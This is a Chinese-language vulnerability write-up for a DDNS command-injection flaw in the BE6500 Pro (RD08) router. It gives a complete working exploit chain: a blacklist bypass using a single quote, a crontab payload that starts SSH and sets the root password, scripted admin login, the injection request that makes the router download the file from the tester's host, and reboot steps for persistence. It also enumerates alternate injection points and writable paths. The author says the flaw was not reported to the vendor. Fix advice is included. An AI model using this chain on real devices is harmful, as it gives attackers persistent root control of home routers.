# 漏洞说明：BE6500 Pro（RD08）DDNS 命令注入提权

| 项 | 值 |
|---|---|
| 影响固件 | 1.1.123（`HARDWARE = RD08`），含 `ddnsv2` 接口的版本 |
| 组件 | `xqnetwork/ddns_add` → `XQDDNS` → `/usr/lib/ddns/update_*_com.sh` |
| 类型 | 已认证（Web 管理员）→ root 本地提权 |
| 结果 | root 任意文件写 → crontab → root shell，重启后自动恢复 |
| 状态 | 未向厂商报告；在自有设备上完成端到端验证 |

文中地址与口令均为占位符。

---

## 1. 根因

`ddns_add` 的 `password` 被原样写入 uci，随后由以 root 运行的 DDNS updater 拼入 `curl` 命令行，
拼接位置位于单引号内部：

```sh
# /usr/lib/ddns/update_cloudflare_com_v4.sh
L122: __PRGBASE="$__PRGBASE --header 'Authorization: Bearer $password' "
L 83: eval "$url"
L132: local url="$__PRGBASE --request GET '$__URLBASE/zones?name=$__DOMAIN'"
```

注入一个 `'` 可闭合 `'Authorization: Bearer …'`，其后的内容不再是密码，而是 curl 自身的参数。
据此构造 `-o <路径> <URL>`，即可将任意 URL 的内容写入任意路径，权限为 root。

写入目标选择 `/etc/crontabs/root`，重启后 crond 读取该文件并拉起 SSH 服务。

## 2. 过滤绕过

该接口对字符串字段执行 `commonstr` 校验，`XQSecureUtil.hackCheck` 的黑名单为：

```
[ ` ; < > | $ & \n ]
```

命中即拒绝，接口返回 1606。

绕过成立的原因有两点：

1. 单引号不在黑名单内；
2. 注入点位于一条 curl 命令内部，无需 `;`、`|`、`&` 启动新命令，追加 curl 参数即可完成利用。

即过滤仅覆盖命令分隔符，而该 sink 不依赖命令分隔符。

实测：`; < > & $` 与换行被拦截；单引号、空格、`/`、`-` 可通过。

## 3. 复现

### 3.1 环境

| 项目 | 要求 |
|---|---|
| 路由器 | BE6500 Pro（RD08），固件 1.1.123，已初始化且后台可登录 |
| 测试主机 | macOS / Linux / Windows，Python 3.8+（仅标准库） |
| 网络 | 主机与路由器同 LAN；主机可访问后台；**路由器可反向访问主机 TCP 8080** |
| 凭据 | 后台管理员口令 |

路由器需能主动连接测试主机（payload 由其拉取）。若启用了访客网络隔离，或主机防火墙
拦截入站 8080，payload 不会被拉取；主机与路由器分属不同网段时需先确认路由可达。

### 3.2 构造 payload

```bash
mkdir -p /tmp/p && cd /tmp/p
cat > root <<'EOF'
* * * * * mkdir -p /data/ssh; [ -s /data/ssh/dropbear_rsa_host_key ] || /usr/bin/dropbearkey -t rsa -f /data/ssh/dropbear_rsa_host_key >/dev/null 2>&1; pidof dropbear >/dev/null || /usr/sbin/dropbear -p 22 -r /data/ssh/dropbear_rsa_host_key
* * * * * printf '<ROOT_PASSWORD>\n<ROOT_PASSWORD>\n' | passwd root >/dev/null 2>&1
EOF
python3 -m http.server 8080 --bind <LH>       # <LH> = 测试主机 LAN 地址
```

第一行确保 SSH 服务存在，第二行设置 root 口令。

### 3.3 获取 stok

登录采用 `newEncryptMode=1`，口令为两层哈希：

```bash
KEY=<后台页面 /cgi-bin/luci/web 中的 key，固件常量>
DEV=<页面中 var deviceId 的值，客户端 MAC>
NONCE="0_${DEV}_$(date +%s)_$((RANDOM%9000+1000))"
H1=$(printf %s "<ADMIN_PASSWORD>${KEY}" | sha256sum | cut -d' ' -f1)
PWD=$(printf %s "${NONCE}${H1}" | sha256sum | cut -d' ' -f1)

curl -s "http://<ROUTER_IP>/cgi-bin/luci/api/xqsystem/login" \
  -d "username=admin&password=${PWD}&logtype=2&nonce=${NONCE}"
# -> {"code":0,"token":"<STOK>",...}
```

连续登录失败 4 次会封禁来源 IP。

### 3.4 提交注入

```bash
curl -s "http://<ROUTER_IP>/cgi-bin/luci/;stok=<STOK>/api/xqnetwork/ddns_add" \
  --data-urlencode "id=8" \
  --data-urlencode "username=Bearer" \
  --data-urlencode "password=x' -o /etc/crontabs/root 'http://<LH>:8080/root" \
  --data-urlencode "domain=p.example.com" \
  --data-urlencode "wanindex=WAN1" \
  --data-urlencode "iptype=0" \
  --data-urlencode "checkinterval=1" \
  --data-urlencode "forceinterval=1" \
  --data-urlencode "enable=1"
# -> {"code":0}
```

`eval` 之后实际执行的命令：

```
curl -sS --stderr /var/run/ddns/cloudflare.err \
     --header 'Authorization: Bearer x' \
     -o /etc/crontabs/root \
     'http://<LH>:8080/root' \
     --header 'Content-Type: application/json' \
     --request GET 'https://api.cloudflare.com/client/v4/zones?name=example.com'
```

### 3.5 重启

```bash
curl -s "http://<ROUTER_IP>/cgi-bin/luci/;stok=<STOK>/api/xqsystem/reboot"
```

重启后 `/etc/init.d/ddns`（S95）按新配置启动 updater，updater 拉取 payload 写入 crontab；
约 60–120 秒后 22 端口可用，使用 payload 中设置的口令登录。

> 文件写入在 `ddns_add` 返回后即刻发生，不依赖重启。重启的作用是让 crond 重新读取
> `/etc/crontabs/root`（crond 不热加载）。若已有 root，`killall crond` 亦可。

一键脚本：

```bash
python3 exploit/ddns_rce.py --host <ROUTER_IP> --password '<ADMIN_PASSWORD>' --root-password '<ROOT_PASSWORD>'
```

## 4. 注入点枚举

单引号上下文不止一处。curl 的 `-o` 按「第几个 URL」配对，而非书写位置，因此不同脚本
需采用不同构造。

| # | 位置 | 字段 | 上下文 |
|---|---|---|---|
| 1 | `update_cloudflare_com_v4.sh:122` | `password` | `--header 'Authorization: Bearer $password'` |
| 2 | `update_cloudflare_com_v4.sh:125` | `username` | `--header 'X-Auth-Email: $username'`（`username != Bearer` 时） |
| 3 | `update_cloudflare_com_v4.sh:126` | `password` | `--header 'X-Auth-Key: $password'`（同上分支） |
| 4 | `update_aliyun_com.sh:87` | `username` | `-H 'Authorization:ACS3-HMAC-SHA256 Credential=${username},...'` |

```bash
# cloudflare：$__PRGBASE 位于 URL 之前，注入的 URL 为第一个 URL
password = x' -o /etc/crontabs/root 'http://LH:LP/root

# aliyun：aliyun 的 URL 位于命令行最前，需用 --next 另起一段 transfer
username = x' --next http://LH:LP/root -o /tmp/aliyun_write '
```

因此「`username` 必须为 `Bearer`」仅为最短路径，封堵该分支并不能消除漏洞。

## 5. 可写路径与持久化

| 路径 | 挂载 | 可写 | 重启保留 |
|---|---|---|---|
| `/`、`/www` | squashfs | 否 | — |
| `/etc` | ramfs（开机自 squashfs 复制） | 是 | 否 |
| `/etc/config`、`/etc/crontabs`、`/etc/ppp`、`/etc/smartvpn`、`/etc/parentalctl`、`/etc/mipctl`、`/etc/datacenterconfig` | `/dev/mapper/sec_cfg` ext4 | 是 | 是 |
| `/etc/shadow`、`/etc/passwd`、`/etc/xqDb` | 软链至 `/data/etc/*` | 是 | 是 |
| `/data` | ubifs（约 9MB，出厂剩余 5–6MB） | 是 | 是 |
| `/tmp` | tmpfs | 是 | 否 |

持久化选择 `/etc/crontabs/root`。

> 注意：`curl -o` 在目标文件无法打开时仍会发出请求（退出码 23）。
> 因此服务端观察到请求不能作为写入成功的判据，需回设备确认文件内容。

## 6. 错误码

| 返回 | 含义 | 处理 |
|---|---|---|
| `1606 操作失败` | `setDdns` 判定参数非法 | 检查 `wanindex=WAN1`、`iptype=0`；password 不含 `; < > & \|` 与换行 |
| `1614 未能查询到该项信息` | `ddns_get_server` 按 id 查询已有记录，非服务商列表 | 与 `ddns_add` 无关联 |
| `1500 Permission denied` | `xqdatacenter/*`，`hardware.disk=0` 硬门 | 与本链无关 |
| `401 not auth` | stok 失效 | 重新登录 |

## 7. 影响

具备后台管理员口令的攻击者可由「修改路由器设置」提升至 root：读取 `/etc/shadow`、
修改分区、部署任意二进制、长期驻留，且不触发刷机检测。

该漏洞需要管理员口令，不属于未授权利用；但 Web 后端以 root 运行，且防护仅依赖
对命令分隔符的黑名单，属于纵深防御缺失。

## 8. 修复建议

根因为 `eval`。最小修改为对四处变量改用双引号：

```diff
- __PRGBASE="$__PRGBASE --header 'Authorization: Bearer $password' "
+ __PRGBASE="$__PRGBASE --header \"Authorization: Bearer $password\" "
```

更彻底的做法：

1. 移除 `send_http_request()` 中的 `eval`，以 argv 数组直接执行；
2. 将 `'` 加入 `commonstr` 黑名单，或在拼接前执行完整的 shell 转义；
3. 降低 Web 后端运行权限，避免配置到命令的转换链路以 root 执行。

用户侧：管理后台不对公网暴露，管理员口令使用强口令且不复用。
`ddnsv2` 编译进 `XQFeatures`，无 uci 开关可关闭。

## 9. 自查

```bash
curl -s "http://<ROUTER_IP>/cgi-bin/luci/;stok=<STOK>/api/xqnetwork/ddns"
```

- `200` + `{"code":0,...}`：存在该接口；
- `404 No page is registered`：无该组路由。
